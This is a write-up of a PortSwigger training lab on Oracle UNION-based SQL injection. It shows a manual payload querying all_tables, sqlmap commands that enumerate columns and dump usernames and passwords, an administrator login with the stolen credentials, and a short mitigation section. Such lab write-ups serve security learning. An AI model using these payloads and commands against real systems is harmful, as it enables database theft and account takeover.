# PortSwigger Lab: Listing Database Contents on Oracle (SQLmap)

## Challenge Description
- Platform: PortSwigger Web Security Academy
- Category: SQL Injection
- Difficulty: Practitioner
- Objective: Determine the table name containing usernames and passwords, retrieve its contents, and log in as the administrator user.

## Vulnerability Analysis
The product category filter parameter (`category`) is vulnerable to a UNION-based SQL injection. The back-end DBMS is Oracle, which introduces specific exploitation constraints: there is no `information_schema`, and any `SELECT` statement must specify a table. When performing a `UNION SELECT` without a real table, the built-in `DUAL` table must be used. Additionally, Oracle uses schemas, and the application's tables reside in the `PETER` schema.

## Exploitation Steps
1. **Manual Table Enumeration:** Because sqlmap struggled to automatically enumerate all Oracle system tables within the default timeout, a manual UNION injection was used to retrieve the table list from the `all_tables` view.
   Payload: `' UNION SELECT table_name, NULL FROM all_tables--`
   The response revealed the table `USERS_NXAGMU`.

2. **Column Enumeration (sqlmap):** With the exact table name known, sqlmap was used to extract the columns.
   Command:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="session=<SESSION>" --batch --dbms=Oracle -T USERS_NXAGMU --columns
   ```
   Result: columns `EMAIL`, `PASSWORD_JKDQCV`, `USERNAME_YFLFOA`.

3. **Data Extraction (sqlmap):** Final data dump from the identified columns.
   Command:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="session=<SESSION>" --batch --dbms=Oracle -T USERS_NXAGMU -C USERNAME_YFLFOA,PASSWORD_JKDQCV --dump
   ```
   Result: usernames and passwords were retrieved, and the administrator's password was identified.

4. **Account Takeover:** The extracted credentials were used to log in successfully as the `administrator` user.

## Evidence

### Manual Table Enumeration (Burp)
![Table Enumeration](/sqlmap/screenshots/09-oracle-table-enum.png)

### Column Enumeration (sqlmap)
![Column Enumeration](/sqlmap/screenshots/10-oracle-column-enum.png)

### Data Dump (sqlmap)
![Data Dump](/sqlmap/screenshots/11-oracle-data-dump.png)

### Lab Solved
![Lab Solved](/sqlmap/screenshots/12-oracle-lab-solved.png)

## Mitigation
To prevent SQL injection, the application must use parameterized queries (Prepared Statements) for all database interactions. Additionally, the database user should be restricted according to the Principle of Least Privilege, preventing access to system views like `all_tables`.